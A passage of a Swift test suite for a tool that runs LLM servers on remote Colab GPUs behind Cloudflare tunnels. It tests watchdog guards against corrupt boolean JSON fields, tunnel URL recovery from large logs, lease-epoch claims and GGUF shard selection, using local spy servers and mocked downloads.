                "HIMALAYA_LLAMA_BIN_ROOT": dir.appendingPathComponent("llama-bin").path,
                "PATH": "/usr/bin:/bin"
            ],
            timeout: .seconds(20)
        )
        #expect(pyRes.exitCode == 0, "stderr: \(pyRes.stderr)\nstdout: \(pyRes.stdout)")
        #expect(pyRes.stdout.contains("AUDIT_PY_REGRESSIONS_OK"))

        // 3. P2-2 JSON bool-is-int guard in remoteShuttleClaimOrInspectScript & himalaya-watchdog.py
        let stateDir = dir.appendingPathComponent("bool-state", isDirectory: true)
        try FileManager.default.createDirectory(at: stateDir, withIntermediateDirectories: true)
        let watchdogCfg = dir.appendingPathComponent("bool-watchdog.json")
        let heartbeatFile = dir.appendingPathComponent("bool-hb")
        let cfStateFile = dir.appendingPathComponent("bool-cf.json")

        // Corrupt owner.json with boolean lease_epoch: true (must be ignored as epoch 0, NOT epoch 1 -> claim yields epoch 1!)
        try AtomicFileStore.writeAtomically(
            Data(#"{"owner_device_id":"dev-000000000001","owner_device_name":"Corrupt","lease_epoch":true,"state":"active","updated_at_epoch":1700000000.0}"#.utf8),
            to: stateDir.appendingPathComponent("owner.json"),
            permissions: 0o600
        )
        // Corrupt watchdog.json with boolean numeric fields: deadline_epoch: true, idle_timeout_s: true, handoff_grace_until: true
        try AtomicFileStore.writeAtomically(
            Data(#"{"deadline_epoch":true,"unlimited":false,"idle_timeout_s":true,"handoff_grace_until":true,"started":true}"#.utf8),
            to: watchdogCfg,
            permissions: 0o600
        )
        try AtomicFileStore.writeAtomically(
            Data(#"{"pid":true,"public_url":"https://bool.trycloudflare.com","is_named":false,"expires_at_epoch":true}"#.utf8),
            to: cfStateFile,
            permissions: 0o600
        )

        let shuttleEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "HIMALAYA_STATE_DIR": stateDir.path,
            "WATCHDOG_STATE_FILE": watchdogCfg.path,
            "HIMALAYA_WATCHDOG_PID_FILE": dir.appendingPathComponent("absent-wd.pid").path,
            "HIMALAYA_WATCHDOG_DEADLINE_FILE": dir.appendingPathComponent("absent-wd.dl").path,
            "HIMALAYA_HEARTBEAT_FILE": heartbeatFile.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": dir.appendingPathComponent("absent-cf.pid").path,
            "HIMALAYA_PROC_MOUNTS_PATH": dir.appendingPathComponent("absent-mounts").path,
            "PATH": "/usr/bin:/bin"
        ]
        let claimScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .claimActive,
            device: ColabDeviceIdentity(deviceID: "dev-1234567890ab", deviceName: "Clean-Mac"),
            expectedEpoch: 0,
            handoffGraceSeconds: nil
        )
        let claimRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", claimScript], environment: shuttleEnv, timeout: .seconds(10))
        #expect(claimRes.exitCode == 0, "stderr: \(claimRes.stderr)")
        let snap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: claimRes.stdout))
        // Because boolean lease_epoch=true was NOT treated as int 1, expectedEpoch=0 CAS succeeded and wrote epoch 1!
        #expect(snap.claimed == true)
        #expect(snap.fencedOut == false)
        #expect(snap.owner?.leaseEpoch == 1)
        // Boolean deadline_epoch / idle_timeout_s / handoff_grace_until / cf pid were all rejected cleanly
        #expect(snap.watchdog?.deadlineEpoch == nil)
        #expect(snap.watchdog?.idleTimeoutSeconds == 0)
        #expect(snap.watchdog?.handoffGraceUntilEpoch == nil)
        #expect(snap.cloudflare?.active == false)
        #expect(snap.cloudflare?.pid == nil)

        // Verify live himalaya-watchdog.py does NOT treat deadline_epoch=true (1.0) or idle_timeout_s=true (1.0) as an expired timer!
        let wdCheckHarness = """
        import ast, http.server, json, os, re, shutil, signal, socket, subprocess, sys, textwrap, threading, time, urllib.request
        src = open(sys.argv[1], "r", encoding="utf-8").read()
        work_dir = sys.argv[2]
        tree = ast.parse(src, filename="<wd-bool>")
        ns = {
            "json": json, "os": os, "re": re, "shutil": shutil, "signal": signal, "socket": socket,
            "subprocess": subprocess, "sys": sys, "textwrap": textwrap, "threading": threading, "time": time, "urllib": urllib,
            "PROC_ROOT": "/proc", "STOP_WAIT_TIMEOUT_S": 2.0, "GPU_MEM_RELEASED_MIB": 1500.0,
            "_LAST_STAGE": "installingWatchdog", "_LAST_FRACTION": 0.0, "_LAST_DL_GB": None, "_LAST_TOTAL_GB": None,
            "_MY_EPOCH": 0, "_SWAP_MANAGED_MODE": False, "_EMIT_LOCK": threading.Lock(), "_OLD_SERVER_STOPPED": False,
            "WATCHDOG_PID_FILE": os.path.join(work_dir, "bwd.pid"),
            "WATCHDOG_CFG_FILE": os.path.join(work_dir, "bwd.json"),
            "WATCHDOG_DEADLINE_FILE": os.path.join(work_dir, "bwd.dl"),
            "WATCHDOG_SCRIPT_FILE": os.path.join(work_dir, "bwd.py"),
            "WATCHDOG_LOG_FILE": os.path.join(work_dir, "bwd.log"),
            "HEARTBEAT_FILE": os.path.join(work_dir, "bhb"),
            "WORKLOAD_READY_FILE": os.path.join(work_dir, "bready"),
            "IDLE_TIMEOUT_S": 0, "MAX_RUN_SECONDS": 0, "PRESERVE_WATCHDOG_DEADLINE": False,
        }
        wanted = {"_emit", "_touch_heartbeat", "_remove_workload_ready_file", "_read_pid_file", "_is_pid_alive",
                  "_is_pgroup_alive", "_read_proc_starttime", "_read_proc_pgid", "_query_gpu_memory_used_mib",
                  "_can_bind_loopback_port", "_stop_process_group_verified", "_read_existing_watchdog_deadline",
                  "_stop_pid_file", "_discover_runtime_addr", "_install_watchdog"}
        for node in tree.body:
            if isinstance(node, ast.FunctionDef) and node.name in wanted:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)
        ns["_install_watchdog"]()
        init_pid = ns["_read_pid_file"](ns["WATCHDOG_PID_FILE"])
        if init_pid:
            try: os.kill(init_pid, signal.SIGKILL)
            except OSError: pass

        hits = []
        class H(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                hits.append(self.path); self.send_response(200); self.end_headers()
            def log_message(self, *a): pass
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            ready_p = os.path.join(work_dir, "bready2")
            hb_p = os.path.join(work_dir, "bhb2")
            open(ready_p, "w").write("ready\\n")
            open(hb_p, "w").write("0\\n")
            os.utime(hb_p, (1.0, 1.0))
            cfg_p = os.path.join(work_dir, "bwd2.json")
            json.dump({
                "deadline_epoch": True, "unlimited": False, "idle_timeout_s": True,
                "handoff_grace_until": False, "cancelled": False,
                "runtime_addr": f"127.0.0.1:{srv.server_address[1]}",
                "heartbeat": hb_p, "ready_file": ready_p, "deadline_file": os.path.join(work_dir, "no.dl"),
                "poll_s": 0.05, "started": True,
            }, open(cfg_p, "w", encoding="utf-8"))
            p = subprocess.Popen([sys.executable, ns["WATCHDOG_SCRIPT_FILE"], cfg_p], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                time.sleep(0.35)
                assert len(hits) == 0, f"watchdog fired /unassign on boolean JSON fields: {hits}"
                assert p.poll() is None, "watchdog exited early on boolean JSON fields"
            finally:
                if p.poll() is None:
                    p.kill(); p.wait(timeout=3)
        finally:
            srv.shutdown(); srv.server_close()
        print("WATCHDOG_BOOL_GUARD_OK")
        """
        let wdBoolRes = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", wdCheckHarness, swapdFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(15)
        )
        #expect(wdBoolRes.exitCode == 0, "stderr: \(wdBoolRes.stderr)\nstdout: \(wdBoolRes.stdout)")
        #expect(wdBoolRes.stdout.contains("WATCHDOG_BOOL_GUARD_OK"))
    }

    @Test("Shuttle E2E 08. v0.16.0 remote compatibility: bounded >1MiB cloudflared.log fallback filtering api.trycloudflare.com, cross-PID CF_STATE_FILE anti-leak, 0o600 upgrade, legacy watchdog detached_offline grace mtime push + claim reset, and dead-PID fail-closed")
    func v016CloudflareLogFallbackAndRemoteStateUpgrade() async throws {
        let dir = try makeTempDir("v016-cf-fallback")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        let stateDir = dir.appendingPathComponent("state", isDirectory: true)
        let watchdogCfg = dir.appendingPathComponent("himalaya-watchdog.json")
        let watchdogPid = dir.appendingPathComponent("himalaya-watchdog.pid")
        let watchdogDl = dir.appendingPathComponent("himalaya-watchdog.deadline")
        let watchdogScript = dir.appendingPathComponent("himalaya-watchdog.py")
        let heartbeatFile = dir.appendingPathComponent("himalaya-heartbeat")
        let cfStateFile = dir.appendingPathComponent("himalaya-cloudflare.json")
        let cfPidFile = dir.appendingPathComponent("himalaya-cloudflared.pid")
        let cfLogFile = dir.appendingPathComponent("himalaya-cloudflared.log")
        let procMountsFile = dir.appendingPathComponent("proc-mounts")
        let driveMountDir = dir.appendingPathComponent("drive", isDirectory: true)
        try FileManager.default.createDirectory(at: stateDir, withIntermediateDirectories: true)

        // Spawn two real dummy child processes inside sandbox: live v0.16.0 cloudflared PID + a distinct alive PID for cross-PID reuse tests.
        let fakeCF = Process()
        fakeCF.executableURL = URL(fileURLWithPath: "/bin/sleep")
        fakeCF.arguments = ["30"]
        try fakeCF.run()
        let otherAlive = Process()
        otherAlive.executableURL = URL(fileURLWithPath: "/bin/sleep")
        otherAlive.arguments = ["30"]
        try otherAlive.run()
        defer {
            for proc in [fakeCF, otherAlive] where proc.isRunning {
                proc.terminate()
                proc.waitUntilExit()
            }
        }

        // Write ONLY v0.16.0 artifacts: pid + oversized (>1 MiB) log (NO himalaya-cloudflare.json, NO owner.json),
        // legacy workload.json (no top-level model_id/display_name/quant_pref), and legacy watchdog.json + legacy watchdog.py (no handoff_grace_until).
        try AtomicFileStore.writeAtomically(Data("\(fakeCF.processIdentifier)\n".utf8), to: cfPidFile, permissions: 0o600)
        let headBanner = """
        2026-04-10T10:00:01Z INF Requesting new quick Tunnel on trycloudflare.com via https://api.trycloudflare.com/tunnel
        2026-04-10T10:00:02Z INF |  https://v016-old-restarted.trycloudflare.com  |
        2026-04-10T10:05:11Z INF Tunnel restarted cleanly
        2026-04-10T10:05:12Z INF |  https://v016-g4-live-96gb.trycloudflare.com  |
        2026-04-10T10:05:13Z INF Registered tunnel connection connIndex=0\n
        """
        // >1 MiB padding between startup banner (head window) and trailing api.trycloudflare.com noise (tail window)
        let noisyMiddle = String(repeating: "2026-04-10T12:00:00Z INF metrics heartbeat ok connIndex=0 quic=healthy bytes=1024\n", count: 14_000)
        let tailNoise = """
        2026-04-10T20:00:01Z WRN transient retry contacting https://api.trycloudflare.com/tunnel
        2026-04-10T20:00:02Z WRN control plane endpoint https://API.trycloudflare.com/healthcheck\n
        """
        let oversizedLogData = Data((headBanner + noisyMiddle + tailNoise).utf8)
        #expect(oversizedLogData.count > 1_048_576, "Precondition: log must exceed 1 MiB to exercise bounded head+tail scanning")
        try AtomicFileStore.writeAtomically(oversizedLogData, to: cfLogFile, permissions: 0o600)

        try AtomicFileStore.writeAtomically(
            Data("""
            {"epoch":1,"phase":"ready","stage":"healthChecking","progress":1.0,"old_server_stopped":false,"measured_vram_gb":95.6,"serving":{"recipe":"llm","repo":"unsloth/Qwen4-35B-A3B-GGUF","quant":"Q8_0","alias":"himalaya-qwen4-35b-a3b","pid":\(fakeCF.processIdentifier),"pgid":\(fakeCF.processIdentifier),"port":8000,"measured_vram_gb":95.6,"context_window":131072},"candidate":null,"error":null,"rolled_back":false,"updated_at":1800000000.0}
            """.utf8),
            to: stateDir.appendingPathComponent("workload.json"),
            permissions: 0o600
        )
        try AtomicFileStore.writeAtomically(
            Data(#"{"deadline_epoch":null,"idle_timeout_s":0,"cancelled":false,"poll_s":15,"started":1799998200.0}"#.utf8),
            to: watchdogCfg,
            permissions: 0o600
        )
        // Legacy v0.16.0 watchdog script on disk (deliberately lacks `handoff_grace_until` handling).
        let legacyWatchdogSource = """
        #!/usr/bin/env python3
        import json, os, sys, time, urllib.request
        def main():
            cp = sys.argv[1]
            while True:
                cfg = json.load(open(cp, "r", encoding="utf-8"))
                if cfg.get("cancelled"): return 0
                now = time.time()
                idle = cfg.get("idle_timeout_s") or 0
                if idle > 0:
                    last = float(cfg.get("started") or now)
                    hb = cfg.get("heartbeat")
                    if hb and os.path.exists(hb):
                        last = max(last, os.path.getmtime(hb))
                    if (now - last) >= idle:
                        addr = cfg.get("runtime_addr")
                        if addr:
                            urllib.request.urlopen(urllib.request.Request(f"http://{addr}/unassign", data=b"", method="POST"), timeout=5)
                        return 0
                time.sleep(max(0.05, float(cfg.get("poll_s") or 15)))
        if __name__ == "__main__": sys.exit(main())
        """
        try AtomicFileStore.writeAtomically(Data(legacyWatchdogSource.utf8), to: watchdogScript, permissions: 0o700)

        #expect(!FileManager.default.fileExists(atPath: cfStateFile.path))
        #expect(!FileManager.default.fileExists(atPath: stateDir.appendingPathComponent("owner.json").path))

        let sandboxEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "HIMALAYA_STATE_DIR": stateDir.path,
            "WATCHDOG_STATE_FILE": watchdogCfg.path,
            "HIMALAYA_WATCHDOG_PID_FILE": watchdogPid.path,
            "HIMALAYA_WATCHDOG_DEADLINE_FILE": watchdogDl.path,
            "HIMALAYA_WATCHDOG_SCRIPT_FILE": watchdogScript.path,
            "HIMALAYA_HEARTBEAT_FILE": heartbeatFile.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": cfPidFile.path,
            "HIMALAYA_CF_LOG_FILE": cfLogFile.path,
            "HIMALAYA_PROC_MOUNTS_PATH": procMountsFile.path,
            "HIMALAYA_DRIVE_MOUNT_POINT": driveMountDir.path,
            "PATH": "/usr/bin:/bin"
        ]

        // 1. inspect_only on >1 MiB log with trailing api.trycloudflare.com noise:
        //    MUST recover the real tunnel URL from head window without being overwritten by api.trycloudflare.com
        //    and WITHOUT mutating CF_STATE_FILE!
        let inspectScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .inspectOnly,
            device: ColabDeviceIdentity(deviceID: "dev-000000000016", deviceName: "Mac-A-v016"),
            expectedEpoch: nil,
            handoffGraceSeconds: nil
        )
        let inspectRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", inspectScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(inspectRes.exitCode == 0, "stderr: \(inspectRes.stderr)")
        let inspectSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: inspectRes.stdout))
        #expect(inspectSnap.owner == nil)
        #expect(inspectSnap.cloudflare?.active == true)
        #expect(inspectSnap.cloudflare?.pid == Int(fakeCF.processIdentifier))
        #expect(inspectSnap.cloudflare?.publicURL == "https://v016-g4-live-96gb.trycloudflare.com")
        #expect(inspectSnap.cloudflare?.expiresAtEpoch == nil)
        #expect(inspectSnap.watchdog?.unlimited == true)
        #expect(inspectSnap.watchdog?.deadlineEpoch == nil)
        #expect(inspectSnap.workload?.serving?.repo == "unsloth/Qwen4-35B-A3B-GGUF")
        #expect(inspectSnap.workload?.serving?.quant == "Q8_0")
        #expect(inspectSnap.workload?.serving?.port == 8000)
        #expect(inspectSnap.workload?.modelID == nil)
        #expect(inspectSnap.workload?.displayName == nil)
        #expect(inspectSnap.workload?.quantPref == nil)
        #expect(!FileManager.default.fileExists(atPath: cfStateFile.path), "inspect_only must not write CF_STATE_FILE")

        // 2. Corrupted / mismatched CF_STATE_FILE cross-PID anti-leak checks:
        // 2a. Corrupted pid (null / bool true) + stale public_url MUST NOT leak stale URL when CF_PID_FILE is alive.
        for badPIDLiteral in ["null", "true"] {
            try AtomicFileStore.writeAtomically(
                Data(#"{"pid":\#(badPIDLiteral),"public_url":"https://stale-corrupt.trycloudflare.com","is_named":false}"#.utf8),
                to: cfStateFile,
                permissions: 0o600
            )
            let badRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", inspectScript], environment: sandboxEnv, timeout: .seconds(10))
            #expect(badRes.exitCode == 0, "stderr: \(badRes.stderr)")
            let badSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: badRes.stdout))
            #expect(badSnap.cloudflare?.active == true)
            #expect(badSnap.cloudflare?.pid == Int(fakeCF.processIdentifier))
            #expect(badSnap.cloudflare?.publicURL == "https://v016-g4-live-96gb.trycloudflare.com", "Corrupt CF_STATE_FILE (pid=\(badPIDLiteral)) must not leak stale public_url")
        }
        // 2b. Different alive PID (simulated PID reuse) in CF_STATE_FILE + stale public_url while CF_PID_FILE holds newer alive fakeCF PID:
        //     CF_PID_FILE MUST win and recover fresh URL from log instead of leaking stale URL!
        try AtomicFileStore.writeAtomically(
            Data(#"{"pid":\#(otherAlive.processIdentifier),"public_url":"https://stale-pid-reuse.trycloudflare.com","is_named":false}"#.utf8),
            to: cfStateFile,
            permissions: 0o600
        )
        let reuseRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", inspectScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(reuseRes.exitCode == 0, "stderr: \(reuseRes.stderr)")
        let reuseSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: reuseRes.stdout))
        #expect(reuseSnap.cloudflare?.active == true)
        #expect(reuseSnap.cloudflare?.pid == Int(fakeCF.processIdentifier))
        #expect(reuseSnap.cloudflare?.publicURL == "https://v016-g4-live-96gb.trycloudflare.com", "Mismatched alive state_pid must yield to alive file_pid and recover fresh URL")

        // Remove stale file and verify clean claim_active(expectedEpoch: 0) upgrades CF_STATE_FILE (0o600) + creates owner.json (epoch=1)
        try? FileManager.default.removeItem(at: cfStateFile)
        let claimScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .claimActive,
            device: ColabDeviceIdentity(deviceID: "dev-000000000016", deviceName: "Mac-A-v016"),
            expectedEpoch: 0,
            handoffGraceSeconds: nil
        )
        let claimRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", claimScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(claimRes.exitCode == 0, "stderr: \(claimRes.stderr)")
        let claimSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: claimRes.stdout))
        #expect(claimSnap.claimed == true)
        #expect(claimSnap.fencedOut == false)
        #expect(claimSnap.owner?.leaseEpoch == 1)
        #expect(claimSnap.cloudflare?.active == true)
        #expect(claimSnap.cloudflare?.publicURL == "https://v016-g4-live-96gb.trycloudflare.com")
        #expect(FileManager.default.fileExists(atPath: cfStateFile.path), "claim_active must upgrade remote CF_STATE_FILE")
        #expect(try filePermissionsOctal(at: cfStateFile) == 0o600)
        let upgradedCF = try #require(try JSONSerialization.jsonObject(with: try AtomicFileStore.readData(at: cfStateFile)) as? [String: Any])
        #expect(upgradedCF["public_url"] as? String == "https://v016-g4-live-96gb.trycloudflare.com")
        #expect((upgradedCF["pid"] as? NSNumber)?.intValue == Int(fakeCF.processIdentifier))
        #expect(upgradedCF["is_named"] == nil)
        #expect(upgradedCF["expires_at_epoch"] is NSNull)

        // 3. P1-1 Legacy v0.16.0 watchdog compatibility on detached_offline(handoff_grace_seconds=7200) with idle_timeout_s=600:
        //    - HEARTBEAT_FILE mtime MUST be pushed forward to grace_until - 600 so legacy watchdog does NOT early-kill GPU!
        //    - Running the real legacy watchdog script against a 127.0.0.1:0 spy HTTP server MUST produce 0 /unassign calls!
        //    - Subsequent claim_active MUST reset HEARTBEAT_FILE mtime back to server_now via os.utime!
        try AtomicFileStore.writeAtomically(
            Data(#"{"deadline_epoch":null,"idle_timeout_s":600,"cancelled":false,"poll_s":15,"started":1700000000.0}"#.utf8),
            to: watchdogCfg,
            permissions: 0o600
        )
        let parkOfflineScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .parkOffline,
            device: ColabDeviceIdentity(deviceID: "dev-000000000016", deviceName: "Mac-A-v016"),
            expectedEpoch: 1,
            handoffGraceSeconds: 7200
        )
        let parkOfflineRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", parkOfflineScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(parkOfflineRes.exitCode == 0, "stderr: \(parkOfflineRes.stderr)")
        let parkOfflineSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: parkOfflineRes.stdout))
        #expect(parkOfflineSnap.claimed == true)
        #expect(parkOfflineSnap.owner?.leaseEpoch == 2)
        let offlineServerNow = try #require(parkOfflineSnap.owner?.serverNowEpoch)
        let offlineGraceUntil = try #require(parkOfflineSnap.watchdog?.handoffGraceUntilEpoch)
        let hbAttrsAfterPark = try FileManager.default.attributesOfItem(atPath: heartbeatFile.path)
        let hbMtimeAfterPark = try #require((hbAttrsAfterPark[.modificationDate] as? Date)?.timeIntervalSince1970)
        let expectedPushedMtime = offlineGraceUntil - 600.0
        #expect(abs(hbMtimeAfterPark - expectedPushedMtime) <= 5.0, "Legacy watchdog detached_offline must push HEARTBEAT_FILE mtime to grace_until - idle_s (\(expectedPushedMtime)), got \(hbMtimeAfterPark)")
        #expect(hbMtimeAfterPark > offlineServerNow + 6000.0)

        // Verify live legacy v0.16.0 watchdog script with idle_timeout_s=600 + old started=1.0 does NOT fire /unassign with pushed mtime!
        let legacyWdVerifyHarness = """
        import http.server, json, os, subprocess, sys, threading, time
        wd_script, hb_path, work_dir = sys.argv[1], sys.argv[2], sys.argv[3]
        hits = []
        class H(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                hits.append(self.path); self.send_response(200); self.end_headers()
            def log_message(self, *a): pass
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            cfg_p = os.path.join(work_dir, "legacy-wd-run.json")
            json.dump({
                "deadline_epoch": None, "idle_timeout_s": 600, "cancelled": False,
                "runtime_addr": f"127.0.0.1:{srv.server_address[1]}",
                "heartbeat": hb_path, "poll_s": 0.05, "started": 1.0,
            }, open(cfg_p, "w", encoding="utf-8"))
            p = subprocess.Popen([sys.executable, wd_script, cfg_p], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                time.sleep(0.30)
                assert len(hits) == 0, f"legacy watchdog fired /unassign despite pushed grace mtime: {hits}"
                assert p.poll() is None, "legacy watchdog exited early despite pushed grace mtime"
            finally:
                if p.poll() is None:
                    p.kill(); p.wait(timeout=3)
        finally:
            srv.shutdown(); srv.server_close()
        print("LEGACY_WD_GRACE_OK")
        """
        let legacyWdRes = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", legacyWdVerifyHarness, watchdogScript.path, heartbeatFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(10)
        )
        #expect(legacyWdRes.exitCode == 0, "stderr: \(legacyWdRes.stderr)\nstdout: \(legacyWdRes.stdout)")
        #expect(legacyWdRes.stdout.contains("LEGACY_WD_GRACE_OK"))

        // Subsequent claim_active MUST reset HEARTBEAT_FILE mtime cleanly back to server_now!
        let reclaimScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .claimActive,
            device: ColabDeviceIdentity(deviceID: "dev-000000000017", deviceName: "Mac-B-Resume"),
            expectedEpoch: 2,
            handoffGraceSeconds: nil
        )
        let reclaimRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", reclaimScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(reclaimRes.exitCode == 0, "stderr: \(reclaimRes.stderr)")
        let reclaimSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: reclaimRes.stdout))
        #expect(reclaimSnap.claimed == true)
        #expect(reclaimSnap.owner?.leaseEpoch == 3)
        let reclaimServerNow = try #require(reclaimSnap.owner?.serverNowEpoch)
        let hbAttrsAfterReclaim = try FileManager.default.attributesOfItem(atPath: heartbeatFile.path)
        let hbMtimeAfterReclaim = try #require((hbAttrsAfterReclaim[.modificationDate] as? Date)?.timeIntervalSince1970)
        #expect(abs(hbMtimeAfterReclaim - reclaimServerNow) <= 5.0, "claim_active must reset future HEARTBEAT_FILE mtime back to server_now (\(reclaimServerNow)), got \(hbMtimeAfterReclaim)")

        // 4. Anti-vacuous fail-closed control: when cloudflared PID is dead, log fallback MUST NOT report active!
        fakeCF.terminate()
        fakeCF.waitUntilExit()
        try? FileManager.default.removeItem(at: cfStateFile)
        let deadRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", inspectScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(deadRes.exitCode == 0, "stderr: \(deadRes.stderr)")
        let deadSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: deadRes.stdout))
        #expect(deadSnap.cloudflare?.active == false, "Dead cloudflared PID must fail closed even when log still contains a URL")
        #expect(deadSnap.cloudflare?.publicURL == nil)
    }

    // MARK: - 8. GLM-5.3-Flash-Maya GGUF Selection, OOM/Error Detail Propagation & Single-Shot llama.cpp Adaptive Refresh

    @Test("Shuttle E2E 09. Python _pick_gguf_files accurately selects GLM-5.3-Flash-Maya-XS IQ1_S shards + mmproj on G4 95.6GB, filters sidecars, and propagates 600-char structured errors")
    func glm53FlashMayaGGUFSelectionAndErrorPropagation() async throws {
        let dir = try makeTempDir("glm53-maya-pick")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        var cfg = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg.customModelRepoID = "peasantsmith/GLM-5.3-Flash-Maya-GGUF"
        cfg.quantization = .auto
        cfg.localPort = 8000

        let scriptSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: cfg,
            maxRunMinutes: 120,
            measuredVRAMGB: 95.6,
            preserveWatchdogDeadline: false
        )
        let scriptFile = dir.appendingPathComponent("swapd_maya.py")
        try AtomicFileStore.writeAtomically(Data(scriptSrc.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, json, os, re, sys, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        tree = ast.parse(src, filename="<swapd-maya>")
        body_no_main = [n for n in tree.body if not isinstance(n, ast.If)]
        ns = {"__name__": "swapd_maya_sandbox"}
        exec(compile(ast.Module(body=body_no_main, type_ignores=[]), "<swapd-maya>", "exec"), ns, ns)

        assert ns["FALLBACK_LLAMA_TAGS"] == ("b13190", "b13186", "b13046"), ns["FALLBACK_LLAMA_TAGS"]

        GIB = 1_073_741_824
        MIB = 1_048_576
        class FakeResp:
            def __init__(self, payload): self._d = json.dumps(payload).encode("utf-8")
            def read(self): return self._d
            def __enter__(self): return self
            def __exit__(self, *a): return False

        # 1. Full peasantsmith/GLM-5.3-Flash-Maya-GGUF realistic tree + G4 95.6 GB budget (~82.1 GB raw, ~81.0 GB after 1.1 GB mmproj)
        maya_tree = [
            {"type": "file", "path": "DFlash2/GLM-5.3-Flash-DFlash2-Q4_K_M.gguf", "lfs": {"size": int(0.65 * GIB)}},
            {"type": "file", "path": "refusal-direction/GLM-5.3-Flash-refusal-direction.gguf", "lfs": {"size": 16 * MIB}},
            {"type": "file", "path": "control-vector/GLM-5.3-Flash-control-vector.gguf", "lfs": {"size": 12 * MIB}},
            {"type": "file", "path": "GLM-5.3-Flash-vocab.gguf", "lfs": {"size": 20 * MIB}},
            {"type": "file", "path": "weird-probe-Q4_K_M.gguf", "lfs": {"size": 120 * MIB}},
            {"type": "file", "path": "vision/mmproj-GLM-5.3-Flash-F16.gguf", "lfs": {"size": int(1.1 * GIB)}},
            {"type": "file", "path": "Maya-XS/GLM-5.3-Flash-Maya-XS-IQ1_S-00001-of-00002.gguf", "lfs": {"size": int(40.0 * GIB)}},
            {"type": "file", "path": "Maya-XS/GLM-5.3-Flash-Maya-XS-IQ1_S-00002-of-00002.gguf", "lfs": {"size": int(33.4 * GIB)}},
            # Larger same-quant IQ1_S stem (exceeds budget) + larger IQ2_XXS / IQ3_XXS stems
            {"type": "file", "path": "Maya-S/GLM-5.3-Flash-Maya-S-IQ1_S-00001-of-00002.gguf", "lfs": {"size": int(45.0 * GIB)}},
            {"type": "file", "path": "Maya-S/GLM-5.3-Flash-Maya-S-IQ1_S-00002-of-00002.gguf", "lfs": {"size": int(41.0 * GIB)}},
            {"type": "file", "path": "Maya-M/GLM-5.3-Flash-Maya-M-IQ2_XXS-00001-of-00003.gguf", "lfs": {"size": int(35.0 * GIB)}},
            {"type": "file", "path": "Maya-M/GLM-5.3-Flash-Maya-M-IQ2_XXS-00002-of-00003.gguf", "lfs": {"size": int(35.0 * GIB)}},
            {"type": "file", "path": "Maya-M/GLM-5.3-Flash-Maya-M-IQ2_XXS-00003-of-00003.gguf", "lfs": {"size": int(26.0 * GIB)}},
        ]
        orig_urlopen = ns["urllib"].request.urlopen
        ns["urllib"].request.urlopen = lambda req, timeout=30: FakeResp(maya_tree)
        try:
            picked_files, picked_total, _ = ns["_pick_gguf_files"](
                "peasantsmith/GLM-5.3-Flash-Maya-GGUF", None, "auto", 82.1, allow_budget_downgrade=True, compute_cap=8.9
            )
            assert picked_files == [
                "Maya-XS/GLM-5.3-Flash-Maya-XS-IQ1_S-00001-of-00002.gguf",
                "Maya-XS/GLM-5.3-Flash-Maya-XS-IQ1_S-00002-of-00002.gguf",
            ], f"Expected Maya-XS IQ1_S 2 shards, got {picked_files}"
            assert abs((picked_total / GIB) - 73.4) < 0.05, f"Unexpected total GiB: {picked_total / GIB}"
